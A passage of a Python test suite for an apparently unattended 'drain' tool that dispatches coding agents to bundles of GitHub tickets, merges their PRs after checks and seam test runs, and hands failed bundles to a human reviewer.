def test_the_agents_bundle_is_one_pr_and_the_rest_stay_ready(sb):
    sb.write_state({1: {}, 2: {}, 3: {}, 4: {}})
    r = sb.drain("--once", env={"TAKE": "2 3"})
    assert r.returncode == 0, r.stderr
    st = sb.state()
    assert st["merged"][0][0] == [1, 2, 3]
    assert [i["state"] for i in st["issues"].values()] == ["closed"] * 3 + ["open"]
    assert sb.labels(4) == ["ready-for-agent"]
    assert sb.dispatch_runs()[0]["argv"][-4:] == ["--clump", "1", "2", "3"]
    assert ["1", "drain bundle: 1 2 3 (of 3 candidates)"] in sb.state()["comments"][-1:]
    assert "#1 #2 #3" in r.stdout


def test_the_chooser_prompt_carries_each_candidates_body_and_comments_capped(sb):
    long_body = "needle " + "x" * 2000 + " TAILMARK\n## Blocked by\n\n- None\n"
    sb.write_state(
        {
            1: {},
            2: {"body": "Fix the parser\nin   two lines\n## Blocked by\n\n- None\n"},
            3: {"body": long_body},
        },
        comments=[["2", "later: also handle tabs"]],
    )
    r = sb.drain("--once")
    assert r.returncode == 0, r.stderr
    prompt = sb.chooser_runs()[0]["prompt"]
    assert (
        "- #2 ticket 2: Fix the parser in two lines ## Blocked by - None later: also handle tabs"
        in prompt
    )
    assert "needle" in prompt
    assert "TAILMARK" not in prompt
    assert len(prompt) < 1500


def test_the_choose_log_holds_the_prompt_the_chooser_judged_from_even_when_it_fails(sb):
    sb.write_state(
        {1: {}, 2: {"body": "distinctive-excerpt\n## Blocked by\n\n- None\n"}}
    )
    sb.drain("--once", env={"CHOOSER_FAIL": "1"})
    log = read(Path(sb.tmp, "logs", "me__repo-implement-1-choose.log"))
    assert "- #2 ticket 2: distinctive-excerpt" in log


def test_the_chooser_prompt_calls_a_drain_a_drain_not_a_run(sb):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain("--once")
    assert r.returncode == 0, r.stderr
    prompt = sb.chooser_runs()[0]["prompt"]
    assert prompt.startswith("Bundle choice for an unattended drain. ")


def test_the_nudge_calls_a_drain_a_drain_not_a_run(sb):
    mod = _drain_mod()
    for pr_up, kind in ((True, mod.TICKET), (False, mod.TICKET), (False, mod.SPEC)):
        assert mod.nudge_text("why.", pr_up, kind).startswith(
            "Unattended drain, no controller: "
        )


def test_the_nudge_and_the_resume_prompt_say_a_step_the_ticket_asks_for_means_no_pr_2227(
    monkeypatch,
):
    mod = _drain_mod()
    sent = []
    monkeypatch.setattr(mod, "prompt_agent", lambda ctx, agent, text: sent.append(text))
    monkeypatch.setattr(mod, "say", lambda *a, **k: None)
    for kind in (mod.TICKET, mod.SPEC):
        sent.clear()
        mod.resume(None, "agent", 1 if kind == mod.SPEC else None)
        texts = [mod.nudge_text("why.", False, kind), *sent]
        assert len(texts) == 2, kind
        for text in texts:
            assert mod.NO_PR_STEP in text, (kind, text)
            assert text.count("put no PR up") == 1, (kind, text)
    assert "no PR up: commit what you have" in mod.NO_PR_STEP


def _drain_mod():
    import importlib.util

    spec = importlib.util.spec_from_file_location("drain_under_test", DRAIN)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_the_consecutive_failure_stop_fires_at_the_counters_limit_and_names_the_log_dir():
    mod = _drain_mod()
    ctx = type("Ctx", (), {"log_dir": "/logs"})()
    assert mod.consecutive_failure_stop(ctx, mod.MAX_CONSECUTIVE_FAILURES - 1) is None
    stop = mod.consecutive_failure_stop(ctx, mod.MAX_CONSECUTIVE_FAILURES)
    assert (
        stop.startswith(
            f"{mod.MAX_CONSECUTIVE_FAILURES} bundles in a row went to Chris"
        )
        and "/logs" in stop
    )


def test_record_bundle_files_results_resets_failures_and_hands_a_failed_bundle_to_chris():
    mod = _drain_mod()
    mod.say = lambda text: None
    ctx = type("Ctx", (), {"log_dir": "/logs"})()
    mod.hand_to_chris = lambda ctx, anchor, reason, kind: [anchor, anchor + 1]
    prog = mod.Progress(None)
    prog.started.append(1)
    prog.failures = 1
    ok = {"outcome": mod.MERGED, "tickets": [1], "via": "PR #9", "sha": "abc"}
    assert mod.record_bundle(ctx, prog, 1, mod.TICKET, [ok], None) is None
    assert (prog.merged, prog.done, prog.failures, prog.started) == ([ok], 1, 0, [])
    assert mod.record_bundle(ctx, prog, 5, mod.TICKET, None, "red seam") is None
    assert (prog.handed, prog.done, prog.failures) == ([([5, 6], "red seam")], 3, 1)
    assert "in a row went to Chris" in mod.record_bundle(
        ctx, prog, 7, mod.TICKET, None, "red seam"
    )


def test_a_failed_hand_off_still_prints_the_bundle_ended_line_for_the_stopped_bundle():
    mod = _drain_mod()
    said = []
    mod.say = said.append
    mod.consecutive_failure_stop = lambda ctx, failures: None

    def refuse(ctx, anchor, reason, kind):
        raise mod.DrainError("gh issue edit failed: HTTP 502")

    mod.hand_to_chris = refuse
    ctx = type(
        "Ctx",
        (),
        {
            "log_dir": "/logs",
            "repo": "o/r",
            "root": "/nowhere",
            "default": "main",
            "bundle_max": 8,
            "want": None,
        },
    )()
    mod.survey = lambda ctx, retry=True: ([], [], [], [], [], {})
    mod.read_frontier = lambda ctx, retry=True: ([], [], [], [], {})
    mod.resumable = lambda ctx, ended: (1, mod.TICKET) if not ended else None
    mod.work = lambda ctx, anchor, others, resumed, started, kind: (
        started.append(1),
        (None, "red seam"),
    )[1]
    result = mod.drain(ctx, 5, "--max 5")
    assert result.stop == "gh issue edit failed: HTTP 502"
    assert "bundle ended: #1  stopped: gh issue edit failed: HTTP 502" in said


def test_next_anchor_says_why_an_empty_queue_has_no_anchor():
    mod = _drain_mod()
    mod.say = lambda text: None
    mod.resumable = lambda ctx, ended: None
    mod.survey = lambda ctx, retry=True: ([], [], [], [], [], {})
    prog = mod.Progress(None)
    assert mod.next_anchor(None, prog) is None
    assert prog.cause == "queue empty"


def test_a_candidate_with_no_body_and_no_comments_is_listed_as_empty_not_blank(sb):
    # A ticket unblocked by native dependencies alone can have an empty body; the
    # fake gh's frontier needs a `Blocked by` body to offer one, so call excerpt directly.
    import importlib.util

    spec = importlib.util.spec_from_file_location("drain_under_test", DRAIN)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    import tracker

    ctx = type(
        "Ctx",
        (),
        {
            "repo": "o/r",
            "tracker": tracker.MemoryTracker([mem_issue(2, ["ready-for-agent"])]),
        },
    )()
    assert mod.excerpt(ctx, 2) == "(empty body, no comments)"


def test_a_candidate_whose_body_cannot_be_read_is_listed_as_unread(sb):
    sb.write_state(
        {1: {}, 2: {}, 3: {"body": "readable body\n## Blocked by\n\n- None\n"}}
    )
    r = sb.drain("--once", env={"FAIL_VIEW": "2"})
    assert r.returncode == 0, r.stderr
    prompt = sb.chooser_runs()[0]["prompt"]
    assert "- #2 ticket 2: (body not read:" in prompt
    assert "- #3 ticket 3: readable body ## Blocked by - None" in prompt


def test_a_chooser_that_fails_or_says_nothing_usable_bundles_the_anchor_alone(sb):
    for env in (
        {"CHOOSER_FAIL": "1", "TAKE": "2"},
        {"CHOOSER_SAY": "no idea", "TAKE": "2"},
    ):
        sb.write_state({1: {}, 2: {}})
        sb.drain("--once", env=env)
        assert sb.dispatch_runs()[-1]["tickets"] == ["1"], env
        assert sb.labels(2) == ["ready-for-agent"], env
        Path(sb.dispatch_log).unlink()
        sb.git(sb.repo, "worktree", "remove", "--force", sb.worktree(1))
        sb.git(sb.repo, "branch", "-D", "implement-1")


def test_a_chooser_pick_that_was_not_offered_or_is_below_the_anchor_is_dropped(sb):
    sb.write_state({1: {}, 2: {}, 3: {}})
    sb.drain("--anchor", "2", "--once", env={"CHOOSER_SAY": "drain bundle: 2 1 9 3 3"})
    assert sb.dispatch_runs()[0]["tickets"] == ["2", "3"]
    assert sb.labels(1) == ["ready-for-agent"]


def gemini_audit_module():
    """`implement/gemini-audit.py`, whose `FETCH_RE` finds the ticket render in the skill."""
    spec = importlib.util.spec_from_file_location(
        "gemini_audit", Path(HERE).parent / "implement" / "gemini-audit.py"
    )
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def rendered(comments):
    """`implement/SKILL.md`'s ticket render of an issue carrying `comments`, all the owner's."""
    assert shutil.which("jq"), "jq must be on PATH: this runs the skill's jq program"
    skill = Path(HERE).parent / "implement" / "SKILL.md"
    program = gemini_audit_module().FETCH_RE.search(skill.read_text())["program"]
    issue = {
        "body": "BODY",
        "comments": [
            {
                "author": {"login": "me"},
                "authorAssociation": "OWNER",
                "createdAt": "2026-09-19T09:00:00Z",
                "isMinimized": False,
                "body": b,
            }
            for b in comments
        ],
    }
    return subprocess.run(
        ["jq", "-r", program],
        input=json.dumps(issue),
        text=True,
        capture_output=True,
        check=True,
    ).stdout


@pytest.mark.parametrize(
    "env",
    [{"TAKE": "2"}, {"CHOOSER_FAIL": "1"}],
    ids=["bundle", "chooser-failed"],
)
def test_the_notes_drain_posts_never_render_as_ticket_text(sb, env):
    sb.write_state({1: {}, 2: {}})
    sb.drain("--once", env=env)
    posted = [b for _, b in sb.raw_state()["comments"]]
    assert any(b.startswith("drain anchor:") for b in posted), posted
    assert any(b.startswith("drain bundle:") for b in posted), posted
    assert rendered(posted) == "BODY\n"


def test_a_hand_over_note_never_renders_as_ticket_text(sb):
    sb.write_state(
        {1: {"labels": ["in-progress"]}},
        comments=[["1", "drain anchor: implement-1" + STATUS_TAIL]],
    )
    sb.drain("--once", env={"HERDR_GONE": "1"})
    posted = [b for _, b in sb.raw_state()["comments"]]
    assert any(b.startswith("drain could not land") for b in posted), (
        "a marked anchor note is still resumed, then handed over"
    )
    assert rendered(posted) == "BODY\n"


def test_a_chooser_past_its_wall_clock_bundles_the_anchor_alone_and_says_why(sb):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain(
        "--once", env={"CHOOSER_SLEEP": "1", "TAKE": "2", "DRAIN_CHOOSER_SECONDS": "1"}
    )
    assert r.returncode == 0, r.stderr + r.stdout
    assert sb.dispatch_runs()[0]["tickets"] == ["1"]
    assert any(
        "drain chooser: #1 alone: " in b and "wall clock" in b
        for i, b in sb.state()["comments"]
        if i == "1"
    ), sb.state()["comments"]


def test_a_chooser_that_fails_leaves_a_comment_saying_so(sb):
    sb.write_state({1: {}, 2: {}})
    sb.drain("--once", env={"CHOOSER_FAIL": "1", "TAKE": "2"})
    notes = [
        b
        for i, b in sb.state()["comments"]
        if i == "1" and b.startswith("drain chooser:")
    ]
    assert len(notes) == 1
    assert "the chooser exited 1" in notes[0]
    assert [b for i, b in sb.state()["comments"] if b.startswith("drain bundle:")] == [
        "drain bundle: 1 (of 1 candidates)"
    ], "the chooser note's digits must never read as bundle members"


def test_the_choosers_bundle_is_cut_to_bundle_max(sb):
    sb.write_state({1: {}, 2: {}, 3: {}})
    sb.drain("--once", "--bundle-max", "2", env={"TAKE": "2 3"})
    assert sb.dispatch_runs()[0]["tickets"] == ["1", "2"]
    assert "at most 1 of them" in sb.chooser_runs()[0]["prompt"]
    assert sb.labels(3) == ["ready-for-agent"]


def test_a_pr_over_bundle_max_is_a_failed_build(sb):
    # The bundle comments name three tickets, one more than the cap, and the PR closes all three.
    sb.write_state({1: {}, 2: {}, 3: {}})
    sb.drain(
        "--once",
        "--bundle-max",
        "2",
        env={"TAKE": "2", "EXTRA_CLOSE": "3", "NOTE_EXTRA": "drain bundle: 1 3"},
    )
    assert "merged" not in sb.state()
    assert "over --bundle-max 2" in sb.handed_comment(1)[0]


def test_a_ticket_the_agent_claimed_but_the_pr_did_not_close_goes_back_to_ready(sb):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain("--once", env={"TAKE": "2", "UNCLOSED": "1"})
    st = sb.state()
    assert st["merged"][0][0] == [1]
    assert sb.labels(2) == ["ready-for-agent"]
    assert st["issues"]["2"]["assignees"] == []
    assert "stopped" not in r.stdout


def test_a_pr_that_does_not_close_the_anchor_is_a_failed_build(sb):
    sb.write_state({1: {}, 2: {}})
    sb.drain("--once", env={"TAKE": "2", "NO_ANCHOR": "1"})
    assert "merged" not in sb.state()
    assert "does not close the anchor #1" in sb.handed_comment(1)[0]


def test_a_failed_bundle_hands_every_claimed_ticket_to_chris_in_one_line(sb):
    sb.write_state({1: {}, 2: {}, 3: {}})
    r = sb.drain("--once", env={"TAKE": "2", "DRAFT_TICKETS": "1"})
    st = sb.state()
    for n in (1, 2):
        assert "ready-for-human" in sb.labels(n)
        assert "in-progress" not in sb.labels(n)
        assert st["issues"][str(n)]["assignees"] == []
        assert "still a draft" in sb.handed_comment(n)[0]
        assert "\n" not in sb.handed_comment(n)[0]
    assert sb.labels(3) == ["ready-for-agent"]
    assert "handed to Chris:\n  #1 #2  " in r.stdout


def test_a_ticket_failing_twice_is_handed_over_and_the_loop_moves_on(sb):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain("--max", "2", env={"FAIL_TICKETS": "1"})
    assert r.returncode == 0, r.stderr
    assert "ready-for-human" in sb.labels(1)
    assert [m[0] for m in sb.state()["merged"]] == [[2]]
    assert [c["n"] for c in sb.dispatch_runs()] == ["1", "2"]
    assert any(c[:3] == ["agent", "prompt", "repo-1"] for c in sb.herdr_calls())


def test_a_pr_that_is_not_clean_is_a_failed_build(sb):
    sb.write_state({1: {}})
    sb.drain("--once", env={"STATUS": "BLOCKED"})
    assert "merged" not in sb.state()
    assert "BLOCKED, not CLEAN" in sb.handed_comment(1)[0]


def test_an_unknown_pr_is_waited_on_until_clean(sb):
    sb.write_state({1: {}})
    sb.drain(
        "--once", env={"STATUS_SEQ": "UNKNOWN UNKNOWN CLEAN", "PR_SETTLE_POLL": "0"}
    )
    assert [m[0] for m in sb.state()["merged"]] == [[1]]


def test_a_failed_check_is_a_failed_build_without_a_wait(sb):
    sb.write_state({1: {}})
    sb.drain("--once", env=dict(RED, RERUN_FAILS="1"))
    assert "merged" not in sb.state()
    assert "has a failed check: gate" in sb.handed_comment(1)[0]


RED = {
    "STATUS": "UNSTABLE",
    "CHECK_CONCLUSION": "FAILURE",
    "DRAIN_RERUN_WAIT": "0.3",  # the wait for a replaced red run, short
    "PR_SETTLE_POLL": "0",
}


def test_a_failed_check_is_rerun_once_and_a_green_rerun_merges(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env=RED)
    assert sb.state()["reruns"] == ["777"]
    assert "re-ran failed checks" in r.stdout and "run 777" in r.stdout
    assert [m[0] for m in sb.state()["merged"]] == [[1]]


def test_a_rerun_waits_for_the_sibling_jobs_still_running(sb):
    # GitHub refuses `rerun --failed` on a run with a job going; `settle` fails on the first red
    sb.write_state({1: {}})
    sb.drain("--once", env=dict(RED, SIBLING_READS="3"))
    assert sb.state()["sib_at_rerun"] == 3
    assert [m[0] for m in sb.state()["merged"]] == [[1]]


def test_a_check_still_red_after_its_rerun_is_handed_over(sb):
    sb.write_state({1: {}})
    sb.drain("--once", env=dict(RED, RERUN_FAILS="1"))
    assert sb.state()["reruns"] == ["777"]  # once, not once per try
    assert "merged" not in sb.state()
    assert "has a failed check: gate" in sb.handed_comment(1)[0]


def test_a_rerun_is_waited_on_while_github_still_shows_the_old_red(sb):
    sb.write_state({1: {}})
    sb.drain("--once", env=dict(RED, RERUN_LAG="2", PR_SETTLE_POLL="0"))
    assert [m[0] for m in sb.state()["merged"]] == [[1]]
    assert sb.state()["reruns"] == ["777"]


@pytest.mark.parametrize(
    "env",
    [
        {"CHECK_URL": "https://example.com/ci/9"},
        {"RERUN_REFUSED": "1"},
        {"STATUS": "DIRTY"},  # a conflict is no runner fault
    ],
)
def test_a_failed_check_with_nothing_to_rerun_is_handed_over_as_before(sb, env):
    sb.write_state({1: {}})
    r = sb.drain("--once", env=dict(RED, **env))
    assert "reruns" not in sb.state()
    assert "re-ran failed checks" not in r.stdout
    assert ("refused" in r.stdout) == ("RERUN_REFUSED" in env)
    assert "merged" not in sb.state()
    assert "has a failed check: gate" in sb.handed_comment(1)[0]


def test_a_base_branch_modified_refusal_is_retried(sb):
    sb.write_state({1: {}})
    sb.drain("--once", env={"BASE_MODIFIED": "2", "PR_SETTLE_POLL": "0"})
    assert [m[0] for m in sb.state()["merged"]] == [[1]]


@pytest.mark.parametrize(
    "env",
    [
        {"STATUS": "DIRTY"},
        dict(RED, RERUN_FAILS="1"),
    ],
)
def test_a_pr_the_wait_refuses_never_reaches_the_seam(sb, env):
    # `verify_pr`'s own settle, not the merge's: the seam is a full test run,
    # so a conflict or a failed check is refused before it, not after.
    marker = str(Path(sb.tmp, "seam-ran"))
    sb.write_state({1: {}})
    sb.set_seam(f"touch {marker}")
    sb.drain(
        "--once", env=dict(env, RESET_TO_OLD="1")
    )  # main moved past the PR's base, so a seam would run
    assert not Path(marker).exists()
    assert "merged" not in sb.state()


def test_a_red_seam_is_a_failed_build(sb):
    sb.write_state({1: {}})
    sb.set_seam("false")
    sb.drain("--once")
    assert "merged" not in sb.state()
    assert "seam `false` failed" in sb.handed_comment(1)[0]


def defer_seam(sb, *lines):
    """A seam that defers the PR of ticket 1 (the tree holds `work-1.txt`) once per line of
    `lines`, printing `obs: <line>` last and exiting 75, then passes; every other tree passes."""
    left = str(Path(sb.tmp, "defers-left"))
    write(left, "".join(x + "\n" for x in lines))
    sb.set_seam(
        f"if test -e work-1.txt && test -s {left}; then echo starting; "
        f'echo "obs: $(head -n 1 {left})"; sed -i 1d {left}; exit 75; fi'
    )


def deferred_notes(sb, pr=101):
    return [
        b
        for p, b in sb.state().get("pr_comments", [])
        if p == str(pr) and b.startswith("deferred:")
    ]


def test_a_deferred_seam_leaves_the_pr_open_and_the_drain_merges_it_after_the_next_bundle(
    sb,
):
    sb.write_state({1: {}, 2: {}, 3: {}})
    defer_seam(sb, "streaming", "recording")
    r = sb.drain("--max", "9")
    assert r.returncode == 0, r.stderr
    # #1 is retried after each other bundle: it defers again after #2, and merges after #3.
    assert [m[0] for m in sb.state()["merged"]] == [[2], [3], [1]], r.stdout
    assert [c["n"] for c in sb.dispatch_runs()] == ["1", "2", "3"]
    assert sb.handed_comment(1) == [] and "ready-for-human" not in sb.labels(1)
    assert not [c for c in sb.herdr_calls() if c[:2] == ["agent", "prompt"]]
    assert deferred_notes(sb) == ["deferred: obs: recording"]
    assert (
        "\ndeferred:\n" not in r.stdout
    )  # merged since: the summary lists no deferred PR
    assert sb.ended_lines(r)[:3] == [
        "bundle ended: #1  deferred: obs: streaming",
        f"bundle ended: #2  merged  https://example.test/pull/102  m{sb.state()['merged'][0][1]}",
        "bundle ended: #1  deferred: obs: recording",
    ]


def test_a_drain_left_with_only_a_deferred_pr_ends_naming_it_and_the_next_drain_merges_it(
    sb,
):
    sb.write_state({1: {}})
    defer_seam(sb, "streaming")
    r = sb.drain()
    assert r.returncode == 0, r.stderr
    assert "merged" not in sb.state()
    assert "deferred:\n  #1  https://example.test/pull/101  obs: streaming" in r.stdout
    assert "in-progress" in sb.labels(1) and sb.handed_comment(1) == []
    r = sb.drain()
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert len(sb.dispatch_runs()) == 1
    assert deferred_notes(sb) == ["deferred: obs: streaming"]


def test_a_deferral_counts_toward_no_limit_so_the_rest_of_the_queue_is_still_worked(sb):
    sb.write_state({1: {}, 2: {}, 3: {}})
    defer_seam(sb, "streaming", "streaming", "streaming")
    r = sb.drain("--max", "2")
    assert [m[0] for m in sb.state()["merged"]] == [[2], [3]], r.stdout
    assert "ended: --max 2 reached" in r.stdout


def test_a_seam_that_defers_saying_nothing_is_noted_as_such_not_with_drains_own_lines(
    sb,
):
    sb.write_state({1: {}})
    sb.set_seam("test -e work-1.txt && exit 75; true")
    sb.drain("--once")
    assert deferred_notes(sb) == ["deferred: the seam exited 75 with no output"]


@pytest.mark.parametrize("code", [1, 74, 76])
def test_any_other_seam_exit_is_still_a_failed_build_with_no_deferred_note(sb, code):
    sb.write_state({1: {}})
    sb.set_seam(f"echo nope; exit {code}")
    r = sb.drain("--once")
    assert "merged" not in sb.state()
    assert sb.handed_comment(1) and deferred_notes(sb) == []
    assert "deferred" not in r.stdout


def test_a_deferred_note_that_cannot_be_posted_still_defers_and_says_so(sb):
    sb.write_state({1: {}})
    defer_seam(sb, "streaming")
    r = sb.drain("--once", env={"PR_COMMENT_FAIL": "1"})
    assert sb.handed_comment(1) == [] and "merged" not in sb.state()
    [line] = sb.ended_lines(r)
    assert line.startswith(
        "bundle ended: #1  deferred: obs: streaming (note not posted: "
    )
    assert line.endswith("fake gh: pr comment refused)")


def test_the_seam_runs_on_the_pr_merged_into_current_main(sb):
    # The PR is built on the commit before main's tip: `tip` comes from
    # main, `work-1.txt` from the PR, so only the merge holds both.
    sb.write_state({1: {}})
    sb.set_seam("test -e tip && test -e work-1.txt")
    write(Path(sb.repo, "tip"), "t\n")
    sb.git(sb.repo, "add", ".")
    sb.git(sb.repo, "commit", "-qm", "tip")
    sb.git(sb.repo, "push", "-q", "origin", "main")
    sb.drain("--once", env={"RESET_TO_OLD": "1"})
    assert [m[0] for m in sb.state().get("merged", [])] == [[1]]


def test_blocked_and_claimed_and_human_tickets_are_skipped(sb):
    sb.write_state(
        {
            1: {"body": "## Blocked by\n\n- #2\n"},
            2: {"labels": ["in-progress"]},
            3: {"labels": ["ready-for-agent", "ready-for-human"]},
            4: {},
        }
    )
    sb.drain("--max", "5")
    assert [c["n"] for c in sb.dispatch_runs()] == ["4"]


def test_a_ticket_taken_since_the_pick_is_not_claimed_over(sb):
    sb.write_state({1: {}, 2: {}})
    sb.drain("--once", env={"TAKE_AFTER_PICK": "1"})
    assert [c["n"] for c in sb.dispatch_runs()] == ["2"]
    assert "in-progress" in sb.labels(1)


def test_a_merge_cleanup_failure_is_a_note_not_a_rebuild(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"CLEANUP_FAIL": "1"})
    assert r.returncode == 0, r.stderr
    assert len(sb.dispatch_runs()) == 1
    assert "merge-cleanup failed: cleanup exploded" in r.stdout
    assert [m[0] for m in sb.state()["merged"]] == [[1]]


def test_a_punctuated_chooser_answer_is_parsed_into_every_ticket(sb):
    sb.write_state({1: {}, 2: {}, 3: {}})
    sb.drain(
        "--once",
        env={"CHOOSER_SAY": "drain bundle: 1, 2,\nand 3.\ndrain bundle: 1, 2, 3."},
    )
    assert sb.dispatch_runs()[0]["tickets"] == ["1", "2", "3"]


def test_a_single_ticket_bundle_records_the_candidates_the_chooser_saw(sb):
    sb.write_state({1: {}, 2: {}, 3: {}, 4: {}})
    sb.drain("--once", env={"TAKE": ""})
    assert ["1", "drain bundle: 1 (of 3 candidates)"] in sb.state()["comments"]


def test_a_chooser_that_echoes_the_count_does_not_pick_it_as_a_ticket(sb):
    sb.write_state({1: {}, 2: {}, 3: {}, 4: {}})
    sb.drain("--once", env={"CHOOSER_SAY": "drain bundle: 1 (of 3 candidates)"})
    assert sb.dispatch_runs()[0]["tickets"] == ["1"]


def test_a_bundle_with_no_candidates_says_zero(sb):
    sb.write_state({1: {}})
    sb.drain("--once")
    assert ["1", "drain bundle: 1 (of 0 candidates)"] in sb.state()["comments"]


def test_a_candidate_count_is_never_read_as_a_ticket(sb):
    # The count 3 equals ticket 3, another worker's live ticket: a failed
    # build of 1 must not hand it to Chris as part of 1's bundle.
    sb.write_state({1: {}, 2: {}, 3: {"labels": ["in-progress"]}, 4: {}, 5: {}})
    sb.drain("--once", env={"FAIL_TICKETS": "1", "TAKE": ""})
    assert ["1", "drain bundle: 1 (of 3 candidates)"] in sb.state()["comments"]
    assert sb.labels(3) == ["in-progress"]
    assert sb.handed_comment(3) == []


def test_a_bundle_comment_left_by_an_earlier_drain_touches_nothing(sb):
    # Ticket 5 is another worker's live ticket; the old note naming it
    # predates this drain's claim of ticket 1, so a failed bundle leaves it be.
    sb.write_state(
        {1: {}, 5: {"labels": ["in-progress"]}}, comments=[["1", "drain bundle: 5"]]
    )
    sb.drain("--once", env={"FAIL_TICKETS": "1"})
    assert "ready-for-human" in sb.labels(1)
    assert sb.labels(5) == ["in-progress"]
    assert sb.handed_comment(5) == []


def test_two_bundles_in_a_row_handed_over_stop_the_loop(sb):
    sb.write_state({1: {}, 2: {}, 3: {}, 4: {}})
    r = sb.drain(env={"FAIL_TICKETS": "1 2 3 4"})
    assert r.returncode == 1
    assert "stopped: 2 bundles in a row" in r.stdout
    assert sb.labels(3) == ["ready-for-agent"]
    assert sb.labels(4) == ["ready-for-agent"]


def test_a_dispatch_whose_github_read_failed_is_passed_over_then_tried_again_2133(sb):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain(env={"READ_FAIL_TICKETS": "1", "READ_FAIL_TIMES": "1"})
    assert r.returncode == 0, r.stdout + r.stderr
    assert [c["n"] for c in sb.dispatch_runs()] == ["1", "2", "1"]
    assert "passed over: #1 implement-dispatch: could not read #1's body" in r.stdout
    assert "stopped:" not in r.stdout
    assert "handed to Chris" not in r.stdout


def test_a_ticket_whose_read_keeps_failing_is_tried_once_per_round_and_never_stops_the_drain_2133(
    sb,
):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain(env={"READ_FAIL_TICKETS": "1"})
    assert r.returncode == 0, r.stdout + r.stderr
    assert [c["n"] for c in sb.dispatch_runs()] == ["1", "2", "1"]
    assert "stopped:" not in r.stdout
    assert sb.labels(1) == ["ready-for-agent"]
    assert "#1 dispatch could not read GitHub for it" in r.stdout


def test_a_dispatch_refusal_stops_the_drain_and_leaves_the_ticket_ready(sb):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain(env={"DISPATCH_REFUSE": "1"})
    assert r.returncode == 1
    assert (
        "stopped: implement-dispatch refused: implement-dispatch: no herdr server is running"
        in r.stdout
    )
    assert sb.labels(1) == ["ready-for-agent"]
    assert len(sb.dispatch_runs()) == 1, (
        "a refusal is the environment's: no second ticket is tried"
    )


def await_calls(sb):
    path = Path(sb.dispatch_log + ".await")
    return (
        [json.loads(line) for line in read(path).splitlines()] if path.exists() else []
    )


def test_drain_waits_for_a_slot_when_dispatch_refuses_at_a_cap_2152(sb):
    sb.write_state({1: {}})
    r = sb.drain(env={"AT_CAP_TIMES": "2"})
    assert r.returncode == 0, r.stdout + r.stderr
    assert [c["n"] for c in sb.dispatch_runs()] == ["1", "1", "1"]
    assert [a[2:] for a in await_calls(sb)] == [["--await-slot"], ["--await-slot"]]
    assert (
        r.stdout.count("waiting: #1 implement-dispatch: 28 implement sessions are live")
        == 2
    )
    assert "bundle ended: #1  merged" in r.stdout
    assert "stopped:" not in r.stdout


def test_a_spec_dispatch_at_a_cap_waits_for_a_spec_runs_slot_2152(sb):
    sb.write_state({1: SPEC, 2: {"parent": 1}})
    r = sb.drain("--once", env={"AT_CAP_TIMES": "1", "SPEC_SLICES": "2"})
    assert r.returncode == 0, r.stdout + r.stderr
    assert [a[2:] for a in await_calls(sb)] == [["--await-slot", "--spec", "1"]]


def test_a_wait_that_reaches_its_bound_dispatches_and_waits_again_2152(sb):
    sb.write_state({1: {}})
    r = sb.drain(env={"AT_CAP_TIMES": "2", "AWAIT_BOUND_TIMES": "2"})
    assert r.returncode == 0, r.stdout + r.stderr
    assert [c["n"] for c in sb.dispatch_runs()] == ["1", "1", "1"]
    assert r.stdout.count("waiting: #1 ") == 2
    assert "bundle ended: #1  merged" in r.stdout
    assert "stopped:" not in r.stdout


def test_a_wait_for_a_slot_that_fails_stops_the_drain_2152(sb):
    sb.write_state({1: {}})
    r = sb.drain(env={"AT_CAP_TIMES": "1", "AWAIT_FAIL": "1"})
    assert r.returncode == 1, r.stdout + r.stderr
    assert "stopped: implement-dispatch --await-slot failed" in r.stdout
    assert "cannot be counted" in r.stdout
    assert len(sb.dispatch_runs()) == 1
    assert sb.labels(1) == ["ready-for-agent"]


def test_the_bundle_is_announced_while_its_worker_is_still_building(sb):
    sb.write_state({1: {"title": "first"}, 2: {"title": "second"}})
    hold = str(Path(sb.tmp, "hold"))
    write(hold, "")
    proc = sb.drain_live("--once", env={"TAKE": "2", "HERDR_HOLD_FILE": hold})
    try:
        ready, _, _ = select.select([proc.stdout], [], [], 20)
        assert ready, "no line from drain while its worker was still working"
        line = proc.stdout.readline()
        assert "merged" not in sb.state(), (
            "the bundle merged while its worker was held working"
        )
    finally:
        Path(hold).unlink()
        _out, _ = proc.communicate(timeout=60)
    for part in ("#1 first", "#2 second", "repo-1"):
        assert part in line
    assert proc.returncode == 0


def machinery(sb, agent=None):
    """Env that makes the sandbox the machinery repo (every fake PR touches `drain/`), with
    herdr listing the idle agent `agent`, if any."""
    env = {
        "RUN_HOLD_REPO": "me/repo",
        "SPEC_RUN_CACHE_DIR": str(Path(sb.tmp, "runs")),
    }
    if agent:
        cwd = Path(DRAIN).parent.parent / ".claude" / "worktrees" / "spec-1"
        env["HERDR_AGENTS"] = json.dumps(
            [{"name": agent, "agent_status": "idle", "cwd": str(cwd)}]
        )
    return env


def test_a_machinery_pr_is_deferred_while_a_spec_run_is_alive_and_merged_once_it_ends(
    sb,
):
    sb.write_state({1: {}})
    sb.set_seam(f"echo ran >> {sb.seam_log}")
    r = sb.drain(env=machinery(sb, "other-spec-9"))
    assert r.returncode == 0, r.stderr
    assert "merged" not in sb.state()
    assert "in-progress" in sb.labels(1) and sb.handed_comment(1) == []
    assert deferred_notes(sb) == [
        "deferred: machinery merge (drain/drain.py) waits on spec run (agent other-spec-9)"
    ]
    assert not Path(sb.seam_log).exists(), "a held PR runs no seam"
    r = sb.drain(env=machinery(sb))
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout + r.stderr


def test_a_drain_alone_merges_its_own_machinery_pr(sb):
    sb.write_state({1: {}})
    r = sb.drain(env=machinery(sb))
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout + r.stderr


def test_a_drain_merges_its_own_spec_runs_machinery_pr_over_that_runs_idle_pane(sb):
    sb.spec_state()
